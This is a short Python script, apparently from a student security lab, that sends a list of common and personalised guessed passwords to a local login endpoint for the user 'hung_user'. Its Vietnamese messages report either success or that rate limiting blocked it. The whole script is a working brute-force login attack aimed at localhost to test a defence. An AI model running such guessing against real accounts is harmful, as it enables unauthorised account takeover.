import sys
import requests

port = sys.argv[1] if len(sys.argv) > 1 else "5000"
url = f"http://127.0.0.1:{port}/login"

PASSWORDS = [
    "123456", "password", "qwerty", "111111", "abc123",
    "hung2024", "hust123", "bk2025", "admin123", "hung123",
    "letmein", "welcome",
]

print(f"=== Đang kiểm thử brute-force tại {url} (user: hung_user) ===")
for i, pw in enumerate(PASSWORDS, start=1):
    res = requests.post(
        url,
        data={"username": "hung_user", "password": pw},
        allow_redirects=False,
        timeout=5,
    )
    if res.status_code == 302:
        print(f"[{i:02d}] {pw:<10} -> HTTP {res.status_code} (THÀNH CÔNG - Tìm ra mật khẩu!)")
        break
    elif res.status_code == 429:
        print(f"[{i:02d}] {pw:<10} -> HTTP {res.status_code} (BỊ CHẶN - Rate Limit kích hoạt!)")
    else:
        print(f"[{i:02d}] {pw:<10} -> HTTP {res.status_code} (Sai mật khẩu)")